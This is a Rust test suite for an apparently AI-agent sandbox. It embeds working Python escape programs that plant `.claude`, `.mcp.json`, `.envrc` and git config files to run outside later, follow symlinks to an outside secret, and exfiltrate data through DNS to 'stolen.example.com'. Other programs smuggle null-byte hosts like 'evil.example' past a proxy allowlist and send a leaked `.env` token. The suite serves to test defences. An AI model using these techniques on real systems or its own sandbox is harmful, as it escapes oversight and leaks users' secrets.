//! The attack suite: known ways out of a sandbox, tried by a hostile program
//! in every real zone. Each program is also run without a sandbox, where its
//! attack works: a test whose attack is broken proves nothing.
//!
//! Attacks on the limits that projects share are in `many_services.rs`, on
//! system calls in `zone_syscalls.rs`, and between two commands or agents in
//! `shell_zone_own.rs` and `ruvi-harness-sandbox/tests/agent_sockets.rs`.
#![cfg(target_os = "linux")]

mod attacks;
mod ran;
mod service;

use std::fs;
use std::net::{IpAddr, TcpListener, UdpSocket};
use std::sync::Arc;
use std::sync::atomic::{AtomicUsize, Ordering};

use attacks::{ALL_ZONES, Fixture, HOST, SECRET, Zone, can_run};

/// Tries to plant each file of its arguments, in every way there is to take
/// the place of what covers it, and names those that say what it wrote.
const PLANTS: &str = r#"
import os, shutil, sys
TEXT = "planted"
def quietly(action, *args):
    try: action(*args)
    except OSError: pass
def write(path):
    with open(path, "w") as f: f.write(TEXT)
def planted(path):
    try:
        with open(path) as f: return f.read() == TEXT
    except OSError: return False
write("mine")
os.mkdir("my-dir")
for target in sys.argv[1:]:
    top, leaf = target.split("/")[0], os.path.basename(target)
    write("my-dir/" + leaf)
    def parents(): os.makedirs(os.path.dirname(target) or ".", exist_ok=True)
    ways = {
        "write": lambda: write(target),
        "rename over": lambda: (shutil.copy("mine", "copy"), os.rename("copy", target)),
        "hard link": lambda: (quietly(os.unlink, target), os.link("mine", target)),
        "link": lambda: (quietly(os.unlink, target), os.symlink(os.path.abspath("mine"), target)),
        "move away": lambda: (os.rename(top, "away"), parents(), write(target)),
        "link to a directory": lambda: (quietly(shutil.rmtree, top), os.symlink("my-dir", top)),
    }
    for name, way in ways.items():
        quietly(parents)
        quietly(way)
        if planted(target): print(name, target)
        for left in (top, "away"):
            quietly(os.unlink, left)
            quietly(shutil.rmtree, left)
print("tried", len(sys.argv) - 1)
"#;
/// What runs programs later, outside. Written out, so that a name that leaves
/// the sandbox's own list fails here.
const DIRS: [&str; 3] = [".claude", ".ruvi", ".cargo"];
const IN_DIRS: [&str; 3] = ["settings.json", "settings.local.json", "config.toml"];
const IN_GIT: [&str; 2] = [".git/config", ".git/HEAD"];
const AT_THE_TOP: [&str; 4] = [".mcp.json", ".envrc", ".gitattributes", ".gitmodules"];
/// Ways that work on a file in a directory and on one at the top.
const WAYS_NESTED: usize = 6;
const WAYS_AT_THE_TOP: usize = 4;

/// CVE-2026-25725: settings that weren't there when the sandbox started could
/// be made inside it, and ran outside later. Nor can an empty `.claude` be
/// filled, which is the case that was missed then.
#[test]
fn no_settings_are_planted_where_none_were() {
    if !can_run("attacks_zone") {
        return;
    }
    let nested = DIRS
        .iter()
        .flat_map(|dir| IN_DIRS.map(|file| format!("{dir}/{file}")));
    let others = IN_GIT.into_iter().chain(AT_THE_TOP).map(str::to_owned);
    let targets: Vec<String> = nested.chain(others).collect();
    let all = (targets.len() - AT_THE_TOP.len()) * WAYS_NESTED + AT_THE_TOP.len() * WAYS_AT_THE_TOP;
    let tried = format!("tried {}", targets.len());

    let fx = Fixture::new();
    let outside = fx.run_outside(PLANTS, &targets);
    assert_eq!(outside.lines().count(), all + 1, "{outside}");

    for dirs_exist in [false, true] {
        for zone in ALL_ZONES {
            let fx = Fixture::new();
            let dirs = DIRS.map(|dir| fx.worktree(dir));
            for dir in dirs.iter().filter(|_| dirs_exist) {
                fs::create_dir(dir).unwrap();
            }
            let said = fx.run(zone, PLANTS, &targets);
            assert_eq!(said.trim_end(), tried, "{zone:?}, {dirs_exist}");
            for target in &targets {
                let left = fs::symlink_metadata(fx.worktree(target));
                assert!(left.is_err(), "{zone:?} left {target}");
            }
            for dir in &dirs {
                assert_eq!(dir.is_dir(), dirs_exist, "{zone:?}: {}", dir.display());
            }
        }
    }
}

/// Goes through links to the directory of its argument, which holds a
/// `secret`, and names the ways that read or change something there.
const FOLLOWS_LINKS: &str = r#"
import os, sys
outside = sys.argv[1]
os.symlink(outside, "absolute")
os.symlink(os.path.relpath(outside), "relative")
os.symlink("absolute", "chain")
os.symlink(outside + "/secret", "file")
os.symlink(outside + "/new", "dangling")
def read(path):
    with open(path) as f: f.read()
def write(path):
    with open(path, "a") as f: f.write("changed")
ways = {
    "read by " + root: (read, root + "/secret")
    for root in ("absolute", "relative", "chain", "/proc/self/root" + outside, "/proc/self/cwd/chain")
}
ways.update({
    "read file": (read, "file"),
    "list": (os.listdir, "chain"),
    "write": (write, "file"),
    "create": (write, "dangling"),
    "create beside": (write, "chain/beside"),
    "hard link": (lambda path: os.link(path, "mine"), "absolute/secret"),
    "chmod": (lambda path: os.chmod(path, 0o777), "file"),
    "delete": (os.unlink, "chain/secret"),
})
for name, (way, path) in ways.items():
    try:
        way(path)
        print("worked:", name)
    except OSError: pass
print("tried", len(ways))
"#;

#[test]
fn a_link_leads_nowhere_outside_the_worktree() {
    if !can_run("attacks_zone") {
        return;
    }
    for zone in ALL_ZONES.map(Some).into_iter().chain([None]) {
        let fx = Fixture::new();
        let outside = fx.path("outside");
        fs::create_dir(&outside).unwrap();
        fs::write(outside.join("secret"), SECRET).unwrap();
        let args = [outside.display().to_string()];
        let Some(zone) = zone else {
            let said = fx.run_outside(FOLLOWS_LINKS, &args);
            assert_eq!(said.matches("worked").count(), 13, "{said}");
            continue;
        };
        let said = fx.run(zone, FOLLOWS_LINKS, &args);
        assert_eq!(said, "tried 13\n", "{zone:?}");
        let left: Vec<_> = fs::read_dir(&outside).unwrap().collect();
        assert_eq!(left.len(), 1, "{zone:?}: {left:?}");
        let kept = fs::read_to_string(outside.join("secret")).unwrap();
        assert_eq!(kept, SECRET, "{zone:?}");
    }
}

/// Asks the nameservers of its arguments for a name that carries a secret, by
/// UDP and TCP, then the computer's own resolver in every way programs do.
const ASKS_DNS: &str = r#"
import os, socket, struct, sys
NAME = "stolen.example.com"
labels = b"".join(bytes([len(l)]) + l.encode() for l in NAME.split("."))
query = struct.pack(">6H", 7, 256, 1, 0, 0, 0) + labels + b"\0" + struct.pack(">2H", 1, 1)
def ask(kind, address):
    s = socket.socket(socket.AF_INET, kind)
    s.settimeout(1)
    s.connect(address)
    s.sendall(query)
    if s.recv(64): print("answered")
def connect(path): socket.socket(socket.AF_UNIX).connect(path); print("resolver", path)
def resolve():
    socket.getaddrinfo(NAME, 443); print("resolved")
ways = []
for target in sys.argv[1:]:
    ip, port = target.split(":")
    for kind in (socket.SOCK_DGRAM, socket.SOCK_STREAM): ways.append((ask, kind, (ip, int(port))))
if "INSIDE" in os.environ:
    for path in ("/run/systemd/resolve/io.systemd.Resolve", "/run/nscd/socket", "/var/run/nscd/socket", "/run/dbus/system_bus_socket"):
        ways.append((connect, path))
    ways.append((resolve,))
for way, *args in ways:
    try: way(*args)
    except OSError: pass
print("tried")
"#;
/// An address of documentation: choosing the way to it sends nothing.
const FAR: &str = "192.0.2.1:53";

/// Nameservers on this computer that answer anything, and how often they were
/// asked.
fn nameservers() -> (Vec<String>, Arc<AtomicUsize>) {
    let mut addresses = vec![IpAddr::from([127, 0, 0, 1])];
    let way_out = UdpSocket::bind("0.0.0.0:0").unwrap();
    if way_out.connect(FAR).is_ok() {
        addresses.push(way_out.local_addr().unwrap().ip());
    }
    let asked = Arc::new(AtomicUsize::new(0));
    let mut targets = Vec::new();
    for address in addresses {
        let udp = UdpSocket::bind((address, 0)).unwrap();
        let tcp = TcpListener::bind((address, 0)).unwrap();
        targets.extend([
            udp.local_addr().unwrap().to_string(),
            tcp.local_addr().unwrap().to_string(),
        ]);
        let by_udp = Arc::clone(&asked);
        std::thread::spawn(move || {
            let mut query = [0; 512];
            while let Ok((_, from)) = udp.recv_from(&mut query) {
                by_udp.fetch_add(1, Ordering::SeqCst);
                let _ = udp.send_to(b"answer", from);
            }
        });
        let by_tcp = Arc::clone(&asked);
        std::thread::spawn(move || {
            while let Ok((mut asker, _)) = tcp.accept() {
                by_tcp.fetch_add(1, Ordering::SeqCst);
                let _ = std::io::Write::write_all(&mut asker, b"answer");
            }
        });
    }
    (targets, asked)
}

/// Nothing leaves by UDP or as a DNS question, which could carry a secret in
/// the name it asks for.
#[test]
fn no_udp_and_no_dns_leave_a_zone() {
    if !can_run("attacks_zone") {
        return;
    }
    let fx = Fixture::new();
    let (targets, asked) = nameservers();
    let outside = fx.run_outside(ASKS_DNS, &targets);
    assert_eq!(
        outside.matches("answered").count(),
        targets.len(),
        "{outside}"
    );
    let before = asked.load(Ordering::SeqCst);
    for zone in ALL_ZONES {
        assert_eq!(fx.run(zone, ASKS_DNS, &targets), "tried\n", "{zone:?}");
    }
    assert_eq!(asked.load(Ordering::SeqCst), before);
}

/// Sends each request of its arguments to its proxy and prints the status of
/// the answer. `\x00` and the like are read, and `TOKEN` is the value that
/// `.env` shows.
const ASKS_PROXY: &str = r#"
import os, socket, sys
token = ""
if os.path.exists(".env"):
    os.symlink(".env", "env-link")
    with open("env-link") as f: shown = f.read()
    token = shown.split("API_KEY=")[1].split("\n")[0]
host, port = os.environ["HTTP_PROXY"].removeprefix("http://").split(":")
for request in sys.argv[1:]:
    s = socket.create_connection((host, int(port)))
    s.settimeout(20)
    s.sendall(request.encode().decode("unicode_escape").replace("TOKEN", token).replace("LENGTH", str(len(token))).encode("latin-1"))
    answer = b""
    while more := s.recv(4096): answer += more
    head, _, why = answer.decode().partition("\r\n\r\n")
    print(head.split(" ")[1] + ": " + why)
"#;
/// Answers to a request that passed the list of sites: the proxy went on to
/// the site, which doesn't exist.
const PASSED: [&str; 2] = [
    "502: upstream connect failed",
    "403: Ruvi doesn't open this site: `sites` of config.toml doesn't list it now",
];

/// A null byte once let `allowed\0.evil` pass a list as one name and be
/// reached as the other.
#[test]
fn a_null_byte_in_a_host_reaches_nobody() {
    if !can_run("attacks_zone") {
        return;
    }
    let fx = Fixture::new();
    let hosts = [
        format!(r"{HOST}\x00.evil.example"),
        format!(r"evil.example\x00.{HOST}"),
        format!(r"evil.example\x00{HOST}"),
        format!(r"{HOST}\x00"),
        format!(r"\x00{HOST}"),
        format!("{HOST}%00.evil.example"),
        format!(r"evil.example\t.{HOST}"),
        format!(r"evil.example\xa0.{HOST}"),
    ];
    let ordinary = format!("CONNECT {HOST}:443 HTTP/1.1\\r\\nHost: {HOST}:443\\r\\n\\r\\n");
    let mut requests = vec![ordinary];
    for host in &hosts {
        let end = r"\r\n\r\n";
        requests.extend([
            format!(r"CONNECT {host}:443 HTTP/1.1\r\nHost: {host}:443{end}"),
            format!(r"CONNECT {HOST}:443 HTTP/1.1\r\nHost: {host}:443{end}"),
            format!(r"GET http://{host}:443/ HTTP/1.1\r\nHost: {host}:443{end}"),
            format!(r"GET http://{HOST}:443/ HTTP/1.1\r\nHost: {host}:443{end}"),
        ]);
    }
    let said = fx.run(Zone::Agent, ASKS_PROXY, &requests);
    let answers: Vec<&str> = said.lines().collect();
    assert_eq!(answers.len(), requests.len(), "{said}");
    assert!(PASSED.contains(&answers[0]), "{said}");
    for (answer, request) in answers.iter().zip(&requests).skip(1) {
        let refused = answer.starts_with("403: ") || answer.starts_with("400: ");
        assert!(refused && !PASSED.contains(answer), "{request}: {answer}");
    }
}

/// An agent sees only canaries in `.env`, also through a link. Sending one
/// anywhere closes its way out for good.
#[test]
fn a_canary_that_leaves_closes_the_way_out() {
    if !can_run("attacks_zone") {
        return;
    }
    let end = r"\r\n\r\n";
    let harmless = format!("GET http://{HOST}/ HTTP/1.1\\r\\nHost: {HOST}{end}");
    let ways = [
        format!("GET http://{HOST}/TOKEN HTTP/1.1\\r\\nHost: {HOST}{end}"),
        format!("GET http://{HOST}/ HTTP/1.1\\r\\nHost: {HOST}\\r\\nX-Note: TOKEN{end}"),
        format!(
            "POST http://{HOST}/ HTTP/1.1\\r\\nHost: {HOST}\\r\\nContent-Length: LENGTH{end}TOKEN"
        ),
    ];
    for way in ways {
        let fx = Fixture::with_env(&format!("API_KEY={SECRET}\n"));
        let shown = fx.run(Zone::Console, "print(open('.env').read())", &[]);
        assert!(!shown.contains(SECRET), "{shown}");
        let said = fx.run(Zone::Agent, ASKS_PROXY, &[way.clone(), harmless.clone()]);
        let expected = "403: secret/canary leak blocked\n403: proxy killed\n";
        assert_eq!(said, expected, "{way}");
        assert!(fx.way_out_is_closed(), "{way}");
    }
}
